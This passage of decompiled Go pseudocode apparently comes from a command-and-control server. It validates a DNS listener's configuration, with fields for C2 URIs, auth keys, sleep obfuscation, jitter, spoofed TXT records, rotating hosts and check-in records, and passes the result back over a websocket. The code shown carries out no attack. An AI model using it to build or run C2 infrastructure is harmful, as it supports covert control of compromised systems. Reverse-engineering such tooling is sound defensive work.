  __int64 v125; // rdx
  void **v126; // r11
  _QWORD *v127; // rax
  __int64 v128; // rcx
  void **v129; // r11
  _QWORD *v130; // rax
  __int64 v131; // rdx
  void **v132; // r11
  _QWORD *v133; // rax
  __int64 v134; // rdx
  void **v135; // r11
  _QWORD *v136; // rax
  __int64 v137; // rdx
  void **v138; // r11
  _QWORD *v139; // rax
  __int64 v140; // rdx
  void **v141; // r11
  _QWORD *v142; // rax
  void *v143; // rsi
  _QWORD *v144; // rax
  void *v145; // rcx
  _QWORD *v146; // rax
  __int64 v147; // rdx
  void **v148; // r11
  _QWORD *v149; // rax
  void *v150; // rsi
  _QWORD *v151; // rax
  void *v152; // rcx
  _QWORD *v153; // rax
  __int64 v154; // rdx
  void **v155; // r11
  _QWORD *v156; // rax
  __int64 v157; // rdx
  void **v158; // r11
  _QWORD *v159; // rax
  __int64 v160; // rdx
  void **v161; // r11
  _QWORD *v162; // rax
  __int64 v163; // rdx
  void **v164; // r11
  _QWORD *v165; // rax
  __int64 v166; // rdx
  void **v167; // r11
  _QWORD *v168; // rax
  __int64 v169; // rdx
  void **v170; // r11
  _QWORD *v171; // rax
  __int64 v172; // rdx
  void **v173; // r11
  _QWORD *v174; // rax
  __int64 v175; // rdx
  void **v176; // r11
  _QWORD *v177; // rax
  __int64 v178; // rdx
  void **v179; // r11
  _QWORD *v180; // rax
  __int64 v181; // rdx
  void **v182; // r11
  _QWORD *v183; // rax
  __int64 v184; // rdx
  void **v185; // r11
  _QWORD *v186; // rax
  __int64 v187; // rdx
  void **v188; // r11
  _QWORD *v189; // rax
  __int64 v190; // rdx
  void **v191; // r11
  _QWORD *v192; // rax
  __int64 v193; // rdx
  void **v194; // r11
  _QWORD *v195; // rax
  __int64 v196; // rdx
  void **v197; // r11
  _QWORD *v198; // rax
  __int64 v199; // rdx
  void **v200; // r11
  _QWORD *v201; // rax
  __int64 v202; // rdx
  void **v203; // r11
  _QWORD *v204; // rax
  __int64 v205; // rdx
  void **v206; // r11
  _QWORD *v207; // rax
  __int64 v208; // rdx
  void **v209; // r11
  _QWORD *v210; // rax
  __int64 v211; // rdx
  void **v212; // r11
  _QWORD *v213; // rax
  __int64 v214; // rdx
  void **v215; // r11
  _QWORD *v216; // rax
  __int64 v217; // rdx
  void **v218; // r11
  _QWORD *v219; // rax
  __int64 v220; // rdx
  void **v221; // r11
  _QWORD *v222; // rax
  __int64 v223; // rdx
  void **v224; // r11
  _QWORD *v225; // rax
  __int64 v226; // rdx
  void **v227; // r11
  __int64 v228; // rax
  _QWORD *v229; // rax
  __int64 v230; // rdx
  void **v231; // r11
  _QWORD *v232; // rax
  __int64 v233; // rdx
  void **v234; // r11
  _QWORD *v235; // rax
  __int64 v236; // rdx
  void **v237; // r11
  _QWORD *v238; // rax
  __int64 v239; // rdx
  void **v240; // r11
  _QWORD *v241; // rax
  __int64 v242; // rdx
  void **v243; // r11
  _QWORD *v244; // rax
  __int64 v245; // rdx
  void **v246; // r11
  _QWORD *v247; // rax
  __int64 v248; // rdx
  void **v249; // r11
  _QWORD *v250; // rax
  __int64 v251; // rdx
  void **v252; // r11
  RTYPE *v253; // rsi
  _QWORD *v254; // rax
  __int64 v255; // rdx
  void **v256; // r11
  _QWORD *v257; // rax
  __int64 v258; // rdx
  void **v259; // r11
  _QWORD *v260; // rax
  __int64 v261; // rdx
  void **v262; // r11
  __int64 v263; // rdx
  void **v264; // r11
  __int64 v265; // rax
  __int64 v266; // rcx
  void *v267; // rax
  __int64 v268; // rbx
  __int64 v269; // rcx
  _QWORD *v270; // rax
  __int64 v271; // rdx
  void **v272; // r11
  _QWORD *v273; // rax
  __int64 v274; // rcx
  void **v275; // r11
  __int64 v276; // rax
  unsigned __int64 v277; // rbx
  uint8 *v278; // rdx
  void **v279; // r11
  _QWORD *v280; // rax
  __int64 v281; // rsi
  void **v282; // r11
  _QWORD *v283; // rax
  void *v284; // rcx
  void **v285; // rax
  __int64 v286; // rbx
  `[1]string` *v287; // rbx
  void *v288; // rdx
  _QWORD *v289; // rax
  __int64 v290; // rsi
  void **v291; // r11
  _QWORD *v292; // rax
  void *v293; // rcx
  _QWORD *v295; // rax
  __int64 v296; // rdx
  void **v297; // r11
  _QWORD *v298; // rax
  __int64 v299; // rdx
  void **v300; // r11
  _QWORD *v301; // rax
  _QWORD *v302; // rax
  __int64 v303; // rdx
  _QWORD *v304; // rax
  __int64 v305; // rdx
  void **v306; // r11
  _QWORD *v307; // rax
  _QWORD *v308; // rax
  void *v309; // rsi
  void **v310; // r11
  _QWORD *v311; // rax
  void *v312; // rdx
  void **v313; // r11
  _QWORD *v314; // rax
  __int64 v315; // rsi
  void **v316; // r11
  _QWORD *v317; // rax
  __int64 v318; // rcx
  void **v319; // r11
  __int64 v320; // rbx
  void *v321; // rcx
  void **v322; // r11
  uint8 *v323; // rcx
  void **v324; // r11
  __int64 v325; // rax
  __int64 v326; // rax
  __int64 v327; // rax
  uint8 *v328; // rcx
  void **v329; // r11
  __int64 v330; // rax
  unsigned __int64 v331; // rbx
  __int64 v332; // rsi
  __int64 v333; // rdx
  __int64 v334; // rdi
  void **v335; // r11
  _QWORD *v336; // rax
  __int64 v337; // rcx
  void **v338; // r11
  _QWORD *v339; // rax
  __int64 v340; // rcx
  void **v341; // r11
  _QWORD *v342; // rax
  unsigned __int8 v343; // [rsp+0h] [rbp-272h]
  unsigned __int8 v344; // [rsp+1h] [rbp-271h]
  __int64 v345; // [rsp+2h] [rbp-270h]
  __int64 v346; // [rsp+Ah] [rbp-268h]
  RTYPE *v347; // [rsp+12h] [rbp-260h]
  RTYPE *v348; // [rsp+1Ah] [rbp-258h]
  __int64 v349; // [rsp+22h] [rbp-250h]
  __int64 v350; // [rsp+2Ah] [rbp-248h]
  __int64 v351; // [rsp+32h] [rbp-240h]
  __int64 v352; // [rsp+3Ah] [rbp-238h]
  __int64 v353; // [rsp+42h] [rbp-230h] BYREF
  __int64 v354; // [rsp+4Ah] [rbp-228h]
  __int64 v355; // [rsp+52h] [rbp-220h]
  __int64 v356; // [rsp+5Ah] [rbp-218h]
  __int64 v357; // [rsp+62h] [rbp-210h]
  __int64 v358; // [rsp+6Ah] [rbp-208h]
  __int64 v359; // [rsp+72h] [rbp-200h]
  __int64 v360; // [rsp+7Ah] [rbp-1F8h]
  __int64 v361; // [rsp+82h] [rbp-1F0h]
  __int64 v362; // [rsp+8Ah] [rbp-1E8h]
  __int64 v363; // [rsp+92h] [rbp-1E0h]
  __int64 v364; // [rsp+9Ah] [rbp-1D8h]
  __int64 v365; // [rsp+A2h] [rbp-1D0h]
  __int64 v366; // [rsp+AAh] [rbp-1C8h]
  __int64 v367; // [rsp+B2h] [rbp-1C0h]
  __int64 v368; // [rsp+BAh] [rbp-1B8h]
  __int64 v369; // [rsp+C2h] [rbp-1B0h]
  __int64 v370; // [rsp+CAh] [rbp-1A8h]
  __int64 v371; // [rsp+D2h] [rbp-1A0h]
  double v372; // [rsp+DAh] [rbp-198h]
  __int64 v373; // [rsp+E2h] [rbp-190h]
  __int64 v374; // [rsp+EAh] [rbp-188h]
  __int64 v375; // [rsp+F2h] [rbp-180h]
  _QWORD *v376; // [rsp+FAh] [rbp-178h]
  _QWORD *v377; // [rsp+102h] [rbp-170h]
  _QWORD *v378; // [rsp+10Ah] [rbp-168h]
  void *v379; // [rsp+112h] [rbp-160h]
  _QWORD *v380; // [rsp+11Ah] [rbp-158h]
  _QWORD *v381; // [rsp+122h] [rbp-150h]
  _QWORD *v382; // [rsp+12Ah] [rbp-148h]
  _QWORD *v383; // [rsp+132h] [rbp-140h]
  _QWORD *v384; // [rsp+13Ah] [rbp-138h]
  _QWORD *v385; // [rsp+142h] [rbp-130h]
  __int64 v386; // [rsp+14Ah] [rbp-128h]
  __int64 v387; // [rsp+152h] [rbp-120h]
  _QWORD *v388; // [rsp+15Ah] [rbp-118h]
  __int64 v389; // [rsp+162h] [rbp-110h]
  __int64 v390; // [rsp+16Ah] [rbp-108h]
  __int64 v391; // [rsp+172h] [rbp-100h]
  __int64 v392; // [rsp+17Ah] [rbp-F8h]
  __int64 v393; // [rsp+182h] [rbp-F0h]
  __int64 v394; // [rsp+18Ah] [rbp-E8h]
  _QWORD *v395; // [rsp+192h] [rbp-E0h]
  __int64 v396; // [rsp+19Ah] [rbp-D8h]
  _QWORD *v397; // [rsp+1A2h] [rbp-D0h]
  _QWORD *v398; // [rsp+1AAh] [rbp-C8h]
  _QWORD *v399; // [rsp+1B2h] [rbp-C0h]
  __int64 v400; // [rsp+1BAh] [rbp-B8h]
  _QWORD *v401; // [rsp+1C2h] [rbp-B0h]
  __int64 v402; // [rsp+1CAh] [rbp-A8h]
  __int64 v403; // [rsp+1D2h] [rbp-A0h]
  void **v404; // [rsp+1DAh] [rbp-98h]
  void *v405; // [rsp+1E2h] [rbp-90h]
  __int64 v406; // [rsp+1EAh] [rbp-88h]
  char *v407; // [rsp+1F2h] [rbp-80h]
  char *v408; // [rsp+1FAh] [rbp-78h]
  char *v409; // [rsp+202h] [rbp-70h]
  char *v410; // [rsp+20Ah] [rbp-68h]
  void *v411; // [rsp+212h] [rbp-60h]
  uint8 *v412; // [rsp+21Ah] [rbp-58h]
  __int64 v413; // [rsp+222h] [rbp-50h]
  __int64 v414; // [rsp+22Ah] [rbp-48h]
  __int64 v415; // [rsp+232h] [rbp-40h]
  __int128 v416; // [rsp+23Ah] [rbp-38h] BYREF
  __int128 v417; // [rsp+24Ah] [rbp-28h]
  __int128 v418; // [rsp+25Ah] [rbp-18h]
  __int64 v419; // [rsp+27Ah] [rbp+8h]
  __int64 v420; // [rsp+282h] [rbp+10h]
  __int64 v421; // [rsp+282h] [rbp+10h]
  __int64 v422; // [rsp+28Ah] [rbp+18h]
  __int64 v423; // [rsp+28Ah] [rbp+18h]
  __int64 v424; // [rsp+292h] [rbp+20h]
  __int64 v425; // [rsp+29Ah] [rbp+28h]
  `[1]string` *`p_[1]string`; // 0:rax.8
  `[1]string` *v427; // 0:rax.8
  $7DBBCC5537056A1186088FA923893621 *v428; // 0:rax.8
  `struct { F uintptr; .autotmp_133 string }` *v429; // 0:rax.8
  __QWORD__BYTE v430; // 0:kr40_16.16
  __QWORD__BYTE v431; // 0:kr50_16.16
  __QWORD__BYTE v432; // 0:kr60_16.16
  __QWORD__BYTE v433; // 0:kr70_16.16
  __QWORD__BYTE v434; // 0:kr80_16.16
  __QWORD__BYTE v435; // 0:kr90_16.16
  __QWORD__BYTE v436; // 0:krA0_16.16
  __QWORD__BYTE v437; // 0:krB0_16.16
  __QWORD__BYTE v438; // 0:krC0_16.16
  __QWORD__BYTE v439; // 0:krD0_16.16
  __QWORD__BYTE v440; // 0:krE0_16.16
  __QWORD__BYTE v441; // 0:krF0_16.16
  __QWORD__BYTE v442; // 0:kr100_16.16
  __QWORD__BYTE v443; // 0:kr110_16.16
  __QWORD__BYTE v444; // 0:kr120_16.16
  __QWORD__BYTE v445; // 0:kr130_16.16
  _2__QWORDs v446; // 0:kr140_16.16

  while ( (unsigned __int64)&v353 <= *(_QWORD *)(v5 + 16) )
  {
    v419 = a1;
    v421 = a2;
    v423 = a3;
    v424 = a4;
    v425 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v419;
    a2 = v421;
    a3 = v423;
    a4 = v424;
    a5 = v425;
  }
  v422 = a3;
  v420 = a2;
  v415 = a4;
  v414 = a5;
  v373 = a1;
  v374 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v374, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v374, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v413 = runtime.convT64(v373);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v374, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v413;
    *v12 = (void *)v413;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v413;
  }
  v10[1] = v11;
  if ( !main.verify_dns_listener_fields(v414) )
    return main.write_websocket(v415, v374);
  v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v414, "listener", 8);
  if ( (RTYPE *)*v13 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v13, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v412 = (uint8 *)v13[1];
  v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "listener_name", 13);
  if ( (RTYPE *)*v14 != &RTYPE_string )
    runtime.panicdottypeE(*v14, &RTYPE_string, &`RTYPE_interface {}`);
  v15 = v14[1];
  if ( *(__int64 *)(v15 + 8) > 256 )
    return main.write_websocket(v415, v374);
  v393 = strings.Replace(1, &unk_90F028, v15, &unk_910A68, 1, -1);
  v354 = v16;
  v17 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "host", 4);
  if ( (RTYPE *)*v17 != &RTYPE_string )
    runtime.panicdottypeE(*v17, &RTYPE_string, &`RTYPE_interface {}`);
  v18 = (__int64 *)v17[1];
  v19 = v18[1];
  v20 = *v18;
  if ( v19 > 256 )
    return main.write_websocket(v415, v374);
  v357 = v19;
  v400 = v20;
  v21 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "obfsleep", 8);
  if ( (RTYPE *)*v21 != &RTYPE_string )
    runtime.panicdottypeE(*v21, &RTYPE_string, &`RTYPE_interface {}`);
  v22 = (__int64 *)v21[1];
  v23 = v22[1];
  v24 = *v22;
  if ( v23 > 256 )
    return main.write_websocket(v415, v374);
  v353 = v23;
  v391 = v24;
  v25 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "port", 4);
  if ( (RTYPE *)*v25 != &RTYPE_string )
    runtime.panicdottypeE(*v25, &RTYPE_string, &`RTYPE_interface {}`);
  v26 = (__int64 *)v25[1];
  v27 = v26[1];
  v28 = *v26;
  if ( v27 > 256 )
    return main.write_websocket(v415, v374);
  v351 = v27;
  v389 = v28;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "sleep", 5)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "sleep", 5) == &RTYPE_float64 )
    {
      v30 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "sleep", 5);
      if ( *(RTYPE **)v30 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v30, &RTYPE_float64, &`RTYPE_interface {}`);
      v29 = (__int64)**(double **)(v30 + 8);
    }
    else
    {
      v29 = 60;
    }
  }
  else
  {
    v29 = 60;
  }
  v359 = v29;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "jitter", 6)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "jitter", 6) == &RTYPE_float64 )
    {
      v32 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "jitter", 6);
      if ( *(RTYPE **)v32 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v32, &RTYPE_float64, &`RTYPE_interface {}`);
      v31 = (__int64)**(double **)(v32 + 8);
    }
    else
    {
      v31 = 40;
    }
  }
  else
  {
    v31 = 40;
  }
  v360 = v31;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "delay_exec", 10)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "delay_exec", 10) == &RTYPE_float64 )
    {
      v34 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "delay_exec", 10);
      if ( *(RTYPE **)v34 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v34, &RTYPE_float64, &`RTYPE_interface {}`);
      v33 = (__int64)**(double **)(v34 + 8);
    }
    else
    {
      v33 = 200;
    }
  }
  else
  {
    v33 = 200;
  }
  v362 = v33;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "dns_interval", 12)._1 != 0 )
  {
    if ( *(RTYPE **)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "dns_interval", 12) == &RTYPE_float64 )
    {
      v36 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "dns_interval", 12);
      if ( *(RTYPE **)v36 != &RTYPE_float64 )
        runtime.panicdottypeE(*(_QWORD *)v36, &RTYPE_float64, &`RTYPE_interface {}`);
      v35 = (__int64)**(double **)(v36 + 8);
    }
    else
    {
      v35 = 100;
    }
  }
  else
  {
    v35 = 100;
  }
  v361 = v35;
  v37 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "os_type", 7);
  if ( (RTYPE *)*v37 != &RTYPE_string )
    runtime.panicdottypeE(*v37, &RTYPE_string, &`RTYPE_interface {}`);
  v38 = (__int64 *)v37[1];
  v39 = v38[1];
  v40 = *v38;
  if ( v39 > 256 )
    return main.write_websocket(v415, v374);
  v352 = v39;
  v390 = v40;
  v41 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "spoofTxt", 8);
  if ( (RTYPE *)*v41 != &RTYPE_string )
    runtime.panicdottypeE(*v41, &RTYPE_string, &`RTYPE_interface {}`);
  v42 = (__int64 *)v41[1];
  v43 = v42[1];
  v44 = *v42;
  if ( v43 > 256 )
    return main.write_websocket(v415, v374);
  v349 = v43;
  v386 = v44;
  v45 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "dnshost-lntdll", 7);
  if ( (RTYPE *)*v45 != &RTYPE_string )
    runtime.panicdottypeE(*v45, &RTYPE_string, &`RTYPE_interface {}`);
  v46 = (__int64 *)v45[1];
  v47 = v46[1];
  v48 = *v46;
  if ( v47 > 256 )
    return main.write_websocket(v415, v374);
  v402 = v48;
  v358 = v47;
  v49 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "checkinA", 8);
  if ( (RTYPE *)*v49 != &RTYPE_string )
    runtime.panicdottypeE(*v49, &RTYPE_string, &`RTYPE_interface {}`);
  v50 = (__int64 *)v49[1];
  v51 = v50[1];
  v52 = *v50;
  if ( v51 > 256 )
    return main.write_websocket(v415, v374);
  v363 = v51;
  v403 = v52;
  v53 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "idleA", 5);
  if ( (RTYPE *)*v53 != &RTYPE_string )
    runtime.panicdottypeE(*v53, &RTYPE_string, &`RTYPE_interface {}`);
  v54 = (__int64 *)v53[1];
  v55 = v54[1];
  v56 = *v54;
  if ( v55 > 256 )
    return main.write_websocket(v415, v374);
  v355 = v55;
  v396 = v56;
  v57 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "rotational_host", 15);
  if ( (RTYPE *)*v57 != &RTYPE_string )
    runtime.panicdottypeE(*v57, &RTYPE_string, &`RTYPE_interface {}`);
  v58 = (__int64 *)v57[1];
  v59 = v58[1];
  v60 = *v58;
  if ( v59 > 256 )
    return main.write_websocket(v415, v374);
  v350 = v59;
  v387 = v60;
  v61 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "useragent", 9);
  if ( (RTYPE *)*v61 != &RTYPE_string )
    runtime.panicdottypeE(*v61, &RTYPE_string, &`RTYPE_interface {}`);
  v62 = (__int64 *)v61[1];
  v63 = v62[1];
  v64 = *v62;
  if ( v63 > 256 )
    return main.write_websocket(v415, v374);
  v345 = v63;
  v375 = v64;
  v65 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "c2_uri", 6);
  v405 = (void *)v65[1];
  v366 = *v65;
  v66 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "c2_authkeys", 11);
  v369 = *v66;
  v406 = v66[1];
  v67 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "die_offline", 11);
  if ( *(RTYPE **)v67 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v67, &RTYPE_bool, &`RTYPE_interface {}`);
  v373 = **(unsigned __int8 **)(v67 + 8);
  v68 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "is_random", 9);
  if ( *(RTYPE **)v68 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v68, &RTYPE_bool, &`RTYPE_interface {}`);
  v344 = **(_BYTE **)(v68 + 8);
  v69 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "auth_type", 9);
  if ( *(RTYPE **)v69 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v69, &RTYPE_bool, &`RTYPE_interface {}`);
  v343 = **(_BYTE **)(v69 + 8);
  v70 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "auth_count", 10);
  if ( *(RTYPE **)v70 != &RTYPE_float64 )
    runtime.panicdottypeE(*(_QWORD *)v70, &RTYPE_float64, &`RTYPE_interface {}`);
  v372 = **(double **)(v70 + 8);
  v71 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, &unk_84C0FF, 3);
  if ( *(RTYPE **)v71 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v71, &RTYPE_bool, &`RTYPE_interface {}`);
  v371 = **(unsigned __int8 **)(v71 + 8);
  v411 = main.interface2slice(v366, (__int64)v405);
  v367 = v72;
  v368 = v73;
  v394 = runtime.makemap(&`RTYPE_map[string]interface {}`, 19, 0);
  v413 = runtime.convTstring(v400, v357);
  v74 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "host", 4);
  *v74 = &RTYPE_string;
  v410 = (char *)&unk_B2D6C0 + 8 * v371;
  v409 = (char *)&unk_B2D6C0 + 8 * v344;
  v408 = (char *)&unk_B2D6C0 + 8 * v343;
  v407 = (char *)&unk_B2D6C0 + 8 * v373;
  if ( dword_B89DB0 != 0 )
  {
    v76 = runtime.gcWriteBarrier2();
    v75 = v413;
    *v76 = (void *)v413;
    v76[1] = (void *)v74[1];
  }
  else
  {
    v75 = v413;
  }
  v74[1] = v75;
  v413 = runtime.convTstring(v389, v351);
  v77 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "port", 4);
  *v77 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v79 = runtime.gcWriteBarrier2();
    v78 = v413;
    *v79 = (void *)v413;
    v79[1] = (void *)v77[1];
  }
  else
  {
    v78 = v413;
  }
  v77[1] = v78;
  v413 = runtime.convTstring(v390, v352);
  v80 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "os_type", 7);
  *v80 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v82 = runtime.gcWriteBarrier2();
    v81 = v413;
    *v82 = (void *)v413;
    v82[1] = (void *)v80[1];
  }
  else
  {
    v81 = v413;
  }
  v80[1] = v81;
  v83 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, &unk_84C0FF, 3);
  *v83 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v84 = (void *)v83[1];
    *runtime.gcWriteBarrier1() = v84;
  }
  v83[1] = v410;
  v413 = runtime.convTslice(v411, v367, v368);
  v85 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_uri", 6);
  *v85 = &`RTYPE_[]string`;
  if ( dword_B89DB0 != 0 )
  {
    v87 = runtime.gcWriteBarrier2();
    v86 = v413;
    *v87 = (void *)v413;
    v87[1] = (void *)v85[1];
  }
  else
  {
    v86 = v413;
  }
  v85[1] = v86;
  v88 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "is_random", 9);
  *v88 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v89 = (void *)v88[1];
    *runtime.gcWriteBarrier1() = v89;
  }
  v88[1] = v409;
  v90 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "auth_type", 9);
  *v90 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v91 = (void *)v90[1];
    *runtime.gcWriteBarrier1() = v91;
  }
  v90[1] = v408;
  v413 = runtime.convTstring(v387, v350);
  v92 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "rotational_host", 15);
  *v92 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v94 = runtime.gcWriteBarrier2();
    v93 = v413;
    *v94 = (void *)v413;
    v94[1] = (void *)v92[1];
  }
  else
  {
    v93 = v413;
  }
  v92[1] = v93;
  v413 = runtime.convTstring(v402, v358);
  v95 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "dnshost-lntdll", 7);
  *v95 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v97 = runtime.gcWriteBarrier2();
    v96 = v413;
    *v97 = (void *)v413;
    v97[1] = (void *)v95[1];
  }
  else
  {
    v96 = v413;
  }
  v95[1] = v96;
  v413 = runtime.convTstring(v396, v355);
  v98 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "idleA", 5);
  *v98 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v100 = runtime.gcWriteBarrier2();
    v99 = v413;
    *v100 = (void *)v413;
    v100[1] = (void *)v98[1];
  }
  else
  {
    v99 = v413;
  }
  v98[1] = v99;
  v413 = runtime.convTstring(v403, v363);
  v101 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "checkinA", 8);
  *v101 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v103 = runtime.gcWriteBarrier2();
    v102 = v413;
    *v103 = (void *)v413;
    v103[1] = (void *)v101[1];
  }
  else
  {
    v102 = v413;
  }
  v101[1] = v102;
  v413 = runtime.convTstring(v386, v349);
  v104 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "spoofTxt", 8);
  *v104 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v106 = runtime.gcWriteBarrier2();
    v105 = v413;
    *v106 = (void *)v413;
    v106[1] = (void *)v104[1];
  }
  else
  {
    v105 = v413;
  }
  v104[1] = v105;
  v413 = runtime.convTstring(v375, v345);
  v107 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "useragent", 9);
  *v107 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v109 = runtime.gcWriteBarrier2();
    v108 = v413;
    *v109 = (void *)v413;
    v109[1] = (void *)v107[1];
  }
  else
  {
    v108 = v413;
  }
  v107[1] = v108;
  v110 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "die_offline", 11);
  *v110 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v111 = (void *)v110[1];
    *runtime.gcWriteBarrier1() = v111;
  }
  v110[1] = v407;
  v413 = runtime.convT64(v359);
  v112 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "sleep", 5);
  *v112 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v114 = runtime.gcWriteBarrier2();
    v113 = v413;
    *v114 = (void *)v413;
    v114[1] = (void *)v112[1];
  }
  else
  {
    v113 = v413;
  }
  v112[1] = v113;
  v413 = runtime.convT64(v360);
  v115 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "jitter", 6);
  *v115 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v117 = runtime.gcWriteBarrier2();
    v116 = v413;
    *v117 = (void *)v413;
    v117[1] = (void *)v115[1];
  }
  else
  {
    v116 = v413;
  }
  v115[1] = v116;
  v413 = runtime.convT64(v362);
  v118 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "delay_exec", 10);
  *v118 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v120 = runtime.gcWriteBarrier2();
    v119 = v413;
    *v120 = (void *)v413;
    v120[1] = (void *)v118[1];
  }
  else
  {
    v119 = v413;
  }
  v118[1] = v119;
  v413 = runtime.convT64(v361);
  v121 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "dns_interval", 12);
  *v121 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v123 = runtime.gcWriteBarrier2();
    v122 = v413;
    *v123 = (void *)v413;
    v123[1] = (void *)v121[1];
  }
  else
  {
    v122 = v413;
  }
  v121[1] = v122;
  v413 = runtime.convTstring(v391, v353);
  v124 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "obfsleep", 8);
  *v124 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v126 = runtime.gcWriteBarrier2();
    v125 = v413;
